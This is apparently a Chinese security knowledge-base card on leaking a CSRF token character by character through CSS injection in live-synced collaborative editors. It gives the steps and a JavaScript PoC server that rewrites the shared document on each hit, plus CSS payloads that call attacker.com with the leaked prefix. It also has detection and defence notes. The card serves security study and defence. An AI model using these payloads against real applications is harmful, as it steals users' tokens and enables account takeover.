---
id: web-generic-xs-leaks-css-live-style-update-iterative-exfil
title: 实时同步样式场景的 CSS 逐字符外带：服务端更新可编辑样式，受害者免刷新连续泄露
type: scenario
domain: web
path: web/generic/xs-leaks
technique: css-live-style-update-iterative-exfil
tags:
- web
- css-injection
- xs-leaks
- exfiltration
- live-update
- collaborative-editor
- no-reload
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1099
  verified_at: '2026-12-13T01:06:27+08:00'
  notes: 已对照原文第6节与图03核对：实时同步样式免刷新逐位外带、服务端改写文档驱动下一轮、generateCss与extract流程一致；未实测
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-css-live-style-update-iterative-exfil/
draft: false
kb_aliases:
- 实时样式更新外带
- 协作文档 CSS 注入
- style 实时同步盲注
- 无刷新 CSS 逐字符泄露
---

## 一句话结论

当 CSS 注入点本身是会被实时同步渲染的内容（HackMD 类协作 Markdown、实时预览编辑器、共享白板等），且页面秘密每次重载都会重置导致传统“重载逐位爆破”只能拿到首字符时，攻击者可以：先注入泄露第一位的样式，服务器收到命中回连后立即把自己的文档内容改成“已知前缀+下一位候选”的样式，受害页面无需刷新即加载新的 style，循环推进直到完整泄露（如 36 位 CSRF token）。

## 原理

- 常规 CSS 盲注依赖“重新加载页面让新 CSS 生效”。若页面上的 CSRF token 每次加载都会重新生成，每次重载只能确定第一位，永远拿不到整串。
- 实时协作类应用把文档内容作为样式实时渲染（Markdown 中内联 style/HTML、实时预览的 CSS），且一名协作者（攻击者）的修改会被实时推送给其他查看者（受害者）。这提供了另一种 CSS 重新评估机制：不刷新页面，改内容即可。
- 攻击回路：① 攻击者在文档中写入泄露第 1 位的 CSS payload（`meta[name=csrf-token][content^="<c>"]` 系列规则 + `head, meta {display:block}`）；② 受害者打开共享文档页面；③ 命中字符触发背景请求到攻击者服务器；④ 攻击者通过协作 API/自动化浏览器把文档内容更新为“已知前缀+第 2 位候选”的 payload；⑤ 受害者页面实时更新样式并发出下一轮回连；⑥ 循环至拼接出完整秘密。
- 该手法把“CSS 重新评估”从浏览器侧（刷新/iframe）转移到服务端侧（文档内容推送），因此单次会话即可完成整串泄露，也可绕过“注入 payload 长度受限”的场景（每轮只放当轮所需规则）。

## 触发条件

- 应用允许攻击者在受害者会打开的文档/页面中写入会被实时同步的 HTML/CSS（协作文档、注释、可共享的样式配置等）。
- 受害者页面中的目标秘密（CSRF token、nonce 等）位于可被属性选择器匹配的元素上（meta/input/script 属性）。
- 攻击者能持续编辑该内容（协作 API、自动化浏览器或普通编辑权限），且修改实时推送到受害者页面（WebSocket 等）。
- CSP 允许图片回连（`img-src`/`default-src` 指向攻击者域名）或存在其它 oracle。
- 目标为 Chromium/WebKit/Safari 等会应用 `<style>` 的现代浏览器（`meta` 场景需 `head,meta{display:block}`）。

## 利用步骤

1. 确定载体：可实时同步的文档（Markdown 的 HTML/style 渲染、协作文档的样式块等）与目标秘密所在元素（如 `meta[name=csrf-token]`）。
2. 写入首轮 payload：`head, meta {display:block;}` + 字符集全量的 `meta[name="csrf-token"][content^="<c>"]{background:url(https://attacker/extract?q=<c>)}`。
3. 受害者打开文档页面，服务器收到第一位命中的回连。
4. 服务器立即把文档内容更新为“已知前缀+下一候选”的规则集（可通过协作 API 或 puppeteer 之类自动化在编辑器中全选覆盖输入）。
5. 受害者页面实时载入新样式，发出下一位回连；重复步骤 4–5 直到完整 secret。
6. 服务器端记录进度（如 `query.length/总长度`），完成后停止更新；拿到 token 后按业务用途使用（如构造请求）。

## PoC

```javascript
// 攻击者服务器：收到回连即按已知前缀生成下一轮样式，并写回协作文档
function generateCss(prefix = "") {
  const charset = '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ-_';
  return `
${prefix}
<style>
  head, meta { display: block; }
  ${charset.split('').map(c => `
    meta[name="csrf-token"][content^="${prefix + c}"] {
      background: url(https://attacker.com/extract?q=${prefix + c})
    }`).join('\n')}
</style>`;
}

app.get('/extract', async (req, res) => {
  const query = req.query.q;          // 命中的前缀
  if (query.length === 36) return res.end(); // 完整 token
  await updateDocument(generateCss(query));  // 通过协作 API/自动化改写文档
  res.end();
});
```

```text
受害者侧时序：
1. 打开共享文档 → 页面渲染攻击者的 <style>
2. token 首位命中 → GET /extract?q=a
3. 攻击者改写文档（第二字 payload）→ 受害者页面实时更新 style
4. 命中 → GET /extract?q=ab
5. 循环至 GET /extract?q=<完整 36 位 token>
```

## 变体与关联

- 变体：若编辑器只支持纯文本 Markdown，可用其 HTML 透传/内联样式能力注入；若无实时推送，退回 iframe/重载方案或 @import 递归链。
- 变体：更新载体也可换成 profile 样式、主题配置等会被他人页面引用的持久化 CSS（结合 CSRF 写入，见 RPO 卡）。
- 关联：`[[web-generic-xs-leaks-css-import-recursion-sequential-exfil]]`（浏览器侧免刷新的另一种实现）；`[[web-generic-xs-leaks-css-attribute-selector-exfil]]`（属性选择器外带原语）；`[[web-generic-xs-leaks-css-invisible-element-selector-bypass]]`（meta/head 可见性处理）。
- 边界：秘密每次访问都变化且无法在一次会话内读完时链不成立；协作内容被 sanitize 掉 style/HTML 时不可用；CSP 禁止外部图片或 `style-src` 限制时无回连；实时同步有延迟/节流时需等待每轮生效。

## 检测与防御

- 检测：协作文档中出现 `[content^=` + `background:url(` 样式；短时间文档内容被反复整体替换并伴随外部图片请求；同一文档被匿名协作者编辑后大量图片回连。
- 防御：协作文档渲染禁用原始 HTML/style（Markdown 跑安全模式）；CSP `style-src`/`img-src` 白名单；敏感 token 不写入可被选择器匹配的 DOM；对文档高频改写与异常外连做监控。
